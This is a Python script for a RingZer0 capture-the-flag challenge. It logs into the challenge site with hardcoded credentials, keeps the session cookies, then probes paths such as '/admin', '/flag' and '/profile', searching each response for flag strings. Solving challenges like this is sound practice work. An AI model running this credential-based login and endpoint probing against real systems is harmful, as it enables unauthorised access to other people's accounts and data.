#!/usr/bin/env python3
import html
import http.cookiejar
import re
import sys
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"
LOGIN = "acaroll"
PASSWORD = "07gk2c"


def clean(s):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", html.unescape(s))).strip()


def flags(text):
    return re.findall(r"FLAG-[A-Za-z0-9_.:-]+|[A-Z0-9_]+\\{[^}]+\\}", clean(text))


def req(op, path="/", data=None):
    body = urllib.parse.urlencode(data).encode() if data is not None else None
    headers = {"User-Agent": "codex-alice-auth/1.0"}
    if data is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    request = urllib.request.Request(urllib.parse.urljoin(BASE, path), data=body, headers=headers)
    with op.open(request, timeout=12) as r:
        return r.status, dict(r.headers), r.read().decode("utf-8", "replace")


def main():
    jar = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    status, headers, text = req(op, "/", {"login": "login", "user##login": LOGIN, "user##password": PASSWORD})
    c = clean(text)
    print(f"LOGIN status={status} cookies={[x.name+'='+x.value for x in jar]} invalid={'Invalid credentials' in c} flags={flags(text)} len={len(text)}")
    print(c[:1200])
    for path in ["/", "/?id=1", "/?id=14", "/?id=22", "/admin", "/flag", "/profile", "/index.php"]:
        try:
            status, headers, text = req(op, path)
            c = clean(text)
            print(f"\n=== {path} status={status} invalid={'Invalid credentials' in c} flags={flags(text)} len={len(text)}")
            print(c[:1400])
        except Exception as e:
            print(f"\n=== {path} ERROR {type(e).__name__}: {e}")


if __name__ == "__main__":
    sys.exit(main())
